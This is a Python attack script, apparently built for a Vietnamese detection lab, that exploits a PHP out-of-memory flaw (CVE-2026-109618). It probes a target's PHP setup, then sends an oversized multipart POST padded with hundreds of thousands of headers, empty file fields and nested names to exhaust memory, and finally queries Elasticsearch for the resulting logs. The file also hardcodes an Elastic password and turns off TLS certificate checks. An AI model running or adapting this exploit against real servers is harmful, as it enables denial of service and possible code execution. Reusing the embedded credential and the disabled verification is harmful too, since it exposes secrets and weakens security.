#!/usr/bin/env python3
"""php2shell.py — CVE-2026-109618 PHP2Shell attacker toolkit.

Khai thác PHP OOM (Allowed memory size exhausted) trong `php_request_startup()`:
  - longjmp() bỏ qua cleanup → request state không hợp lệ
  - mod_php: php_request_shutdown() xử lý state nửa vời → RCE (pre-condition)
  - FPM: worker abort → Apache 503 "Broken pipe"

Recon → OOM attack → verify Elastic.

Cách dùng:

  # 1. Recon — check PHP version + limits
  python php2shell.py --target http://10.1.50.20:8082/index.php --recon

  # 2. OOM attack — send multipart with large headers/empty files
  python php2shell.py --target http://10.1.50.20:8082/index.php --oom 400000

  # 3. Verify Elastic
  python php2shell.py --es --kw "Allowed memory size"

Target yêu cầu:
  - PHP (mod_php hoặc FPM) chấp nhận POST multipart, memory_limit nhỏ
  - Lab hiện tại: PHP 8.4.26 upstream, memory_limit=16M (bare-metal FPM tại :8082)
"""
import argparse
import http.client
import json
import ssl
import base64
import sys
import time
import urllib.request
from urllib.parse import urlparse

sys.stdout.reconfigure(encoding="utf-8", errors="replace")


# ============================================================
# PAYLOAD BUILDING
# ============================================================

def build_payload(headers_per_part, parts, empties, nest):
    """Multipart payload: 3 chiến lược OOM từ advisory GHSA-w8hw-w9fx-j79w.

    1. Header vô số: chi phí RAM >> wire
    2. Empty file control: filename="" tạo metadata KHÔNG tính quota
    3. Tên field lồng nhau: nhân chi phí array lồng
    """
    boundary = "----php2shell" + str(int(__import__("time").time()))
    parts_out = []
    for p in range(parts):
        # field thường, tên lồng nhau
        parts_out.append(f"--{boundary}\r\n")
        name = f"f{p}"
        for k in range(nest):
            name += f"[k{k}]"
        parts_out.append(f'Content-Disposition: form-data; name="{name}"\r\n\r\nv\r\n')

        # headers vô số
        parts_out.append(f"--{boundary}\r\n")
        parts_out.append(f'Content-Disposition: form-data; name="h{p}"\r\n')
        buf = ""
        for h in range(headers_per_part):
            buf += f"X-Pad-{h}: {'a' * 32}\r\n"
            if len(buf) > 65536:
                parts_out.append(buf)
                buf = ""
        if buf:
            parts_out.append(buf)
        parts_out.append("\r\nv\r\n")

        # empty file control
        for e in range(empties):
            name = f"u{p}_{e}"
            for k in range(nest):
                name += f"[k{k}]"
            parts_out.append(f"--{boundary}\r\n")
            parts_out.append(f'Content-Disposition: form-data; name="{name}"; filename=""\r\n')
            parts_out.append("Content-Type: application/octet-stream\r\n\r\n\r\n")

    parts_out.append(f"--{boundary}--\r\n")
    return "".join(parts_out), boundary


def send_body(target, body, boundary, timeout=180):
    pu = urlparse(target)
    is_https = pu.scheme == "https"
    cls = http.client.HTTPSConnection if is_https else http.client.HTTPConnection
    c = cls(pu.hostname, pu.port or (443 if is_https else 80), timeout=timeout)
    path = pu.path or "/index.php"
    c.request("POST", path, body=body,
              headers={"Content-Type": f"multipart/form-data; boundary={boundary}",
                       "Content-Length": str(len(body)),
                       "User-Agent": "Mozilla/5.0 Firefox/115.0"})
    try:
        r = c.getresponse()
        data = r.read()[:200]
        return r.status, data
    except (http.client.RemoteDisconnected, ssl.SSLError, TimeoutError) as e:
        return "TIMEOUT", b""
    except Exception as e:
        return "ERR", str(e).encode()


# ============================================================
# MODES
# ============================================================

def mode_recon(target):
    print("=" * 70, flush=True)
    print("BƯỚC 1 — RECON: check PHP version / limits / CVE-2026-109618 surface",
          flush=True)
    print("=" * 70, flush=True)
    # Thử GET /index.php → PHP header
    pu = urlparse(target)
    cls = http.client.HTTPSConnection if pu.scheme == "https" else http.client.HTTPConnection
    c = cls(pu.hostname, pu.port or (443 if pu.scheme == "https" else 80), timeout=15)
    path = pu.path.replace("index.php", "") or "/"
    c.request("GET", path)
    r = c.getresponse()
    body = r.read().decode("utf-8", "replace")
    headers = {k.lower(): v for k, v in r.getheaders()}
    print(f"[+] HTTP {r.status}", flush=True)
    print(f"    Content-Type: {headers.get('content-type', '?')}")
    print(f"    X-Powered-By: {headers.get('x-powered-by', 'n/a')}")
    print(f"    body: {body[:200]}")

    print()
    print("Hints:")
    if "sapi=fpm-fcgi" in body:
        print("   • SAPI = fpm-fcgi — FastCGI mode. Attacker có thể đạt pre-condition.")
        print("     (mod_php sẽ cho phép longjmp + shutdown state, khả năng cao hơn)")
    if "sapi=apache2handler" in body:
        print("   • SAPI = apache2handler (mod_php) — đúng điều kiện CVE-2026-109618 ✅")
    if "memory_limit" in body:
        m = [line for line in body.split("\n") if "memory_limit" in line]
        for mm in m:
            print(f"   • {mm.strip()}")

    # Thử nhỏ: POST để xem có nhận body không
    print()
    print("[*] Test POST nhỏ để xem có nhận body không...")
    small, sb = build_payload(5, 1, 0, 1)
    rc, rd = send_body(target, small, sb)
    print(f"    HTTP {rc} | {rd[:100]}")


def mode_oom(target, headers_per_part=400000, parts=2, empties=200, nest=4, timeout=180):
    print("=" * 70, flush=True)
    print("BƯỚC 2 — PHP OOM ATTACK (CVE-2026-109618 pre-condition)", flush=True)
    print(f"  parts = {parts}", flush=True)
    print(f"  headers/part = {headers_per_part}", flush=True)
    print(f"  empty file controls/part = {empties}", flush=True)
    print(f"  nested depth = {nest}", flush=True)
    print(f"  timeout = {timeout}s", flush=True)
    print("=" * 70, flush=True)

    body, boundary = build_payload(headers_per_part, parts, empties, nest)
    print(f"[*] Payload size: {len(body):,} bytes", flush=True)

    status, data = send_body(target, body, boundary, timeout)
    print(f"[+] HTTP {status}", flush=True)
    if data:
        print(f"    response: {data.decode('utf-8', 'replace')[:200]}", flush=True)

    if status == 503:
        print()
        print("✅ HTTP 503 — PHP OOM trong php_request_startup().")
        print("   → mod_php: pre-condition RCE. FPM: worker abort.")
        print("   → Xem log:")
        print("      tail /var/log/php84-cvelab-error.log")
        print("      → 'PHP Fatal error: Allowed memory size ... in Unknown on line 0'")
    elif status == 200:
        print()
        print("⚠️  HTTP 200 — app chạy bình thường, không OOM.")
        print("   → Có thể patch đã áp dụng, hoặc cần tăng cường độ payload.")
        print("   → Thử tăng --oom 600000 hoặc giảm memory_limit của lab.")
    elif status == "TIMEOUT":
        print()
        print("⚠️  Request TIMEOUT — có thể server quá tải hoặc worker chết.")
    else:
        print("⚠️  Không rõ — xem log PHP và Apache.")


def mode_esquery(kw, since, size, user, pwd, es_host):
    print("=" * 70, flush=True)
    print("BƯỚC 3 — VERIFY: Elastic đã có log PHP OOM chưa?", flush=True)
    print(f"  Keyword  : {kw}", flush=True)
    print(f"  Lookback : {since} phút", flush=True)
    print("=" * 70, flush=True)

    H = {"Authorization": "Basic " + base64.b64encode(f"{user}:{pwd}".encode()).decode(),
         "Content-Type": "application/json"}
    ES = f"https://{es_host}:9200"
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    q = {"query": {"bool": {"must": [
            {"match_phrase": {"message": kw}}],
            "filter": [{"range": {"@timestamp": {"gte": f"now-{since}m"}}}]}},
         "size": size, "sort": [{"@timestamp": {"order": "desc"}}]}
    req = urllib.request.Request(ES + "/logs-*/_search", method="POST",
                                 headers=H, data=json.dumps(q).encode())
    with urllib.request.urlopen(req, timeout=45, context=ctx) as r:
        d = json.loads(r.read())
    hits = d.get("hits", {}).get("total")
    print(f"Hits: {hits}", flush=True)
    for h in d.get("hits", {}).get("hits", []):
        s = h["_source"]
        ts = s.get("@timestamp")
        ds = (s.get("data_stream") or {}).get("dataset", "-")
        msg = (s.get("message") or "")[:300]
        print(f"  {ts} | ds={ds} | {msg}")
    print()
    if hits and isinstance(hits, dict) and hits.get("value", 0) > 0:
        print(f"  ✅ Log về Elastic ({hits.get('value')}). PHP2Shell OOM recorded.")
    else:
        print(f"  ❌ Log chưa về Elastic — check clock skew, pipeline, rules.")


# ============================================================
# MAIN
# ============================================================

def main():
    ap = argparse.ArgumentParser(
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--target", help="URL PHP, vd http://10.1.50.20:8082/index.php")
    ap.add_argument("--recon", action="store_true", help="Bước 1: check PHP version/limits")
    ap.add_argument("--oom", type=int, default=400000,
                    help="Bước 2: #headers/part (default 400000, ~19MB payload)")
    ap.add_argument("--parts", type=int, default=2, help="Bước 2: #parts")
    ap.add_argument("--empties", type=int, default=200, help="Bước 2: #empty file/part")
    ap.add_argument("--nest", type=int, default=4, help="Bước 2: nested depth")
    ap.add_argument("--es", action="store_true", help="Bước 3: query Elastic")
    ap.add_argument("--kw", default="Allowed memory size", help="keyword cho --es")
    ap.add_argument("--since", type=int, default=60, help="minutes lookback for --es")
    ap.add_argument("--size", type=int, default=10, help="max records for --es")
    ap.add_argument("--es-user", default="elastic", help="Elastic user")
    ap.add_argument("--es-pass", default="9RgTFME7n=mGDMCydT4z", help="Elastic password")
    ap.add_argument("--es-host", default="10.1.10.10", help="Elastic host")
    ap.add_argument("--timeout", type=int, default=180, help="HTTP timeout giây")
    args = ap.parse_args()

    if args.es:
        mode_esquery(args.kw, args.since, args.size, args.es_user, args.es_pass, args.es_host)
        return

    if not args.target:
        print(__doc__)
        return

    if args.recon:
        mode_recon(args.target)
        return

    mode_oom(args.target, args.oom, args.parts, args.empties, args.nest, args.timeout)


if __name__ == "__main__":
    main()
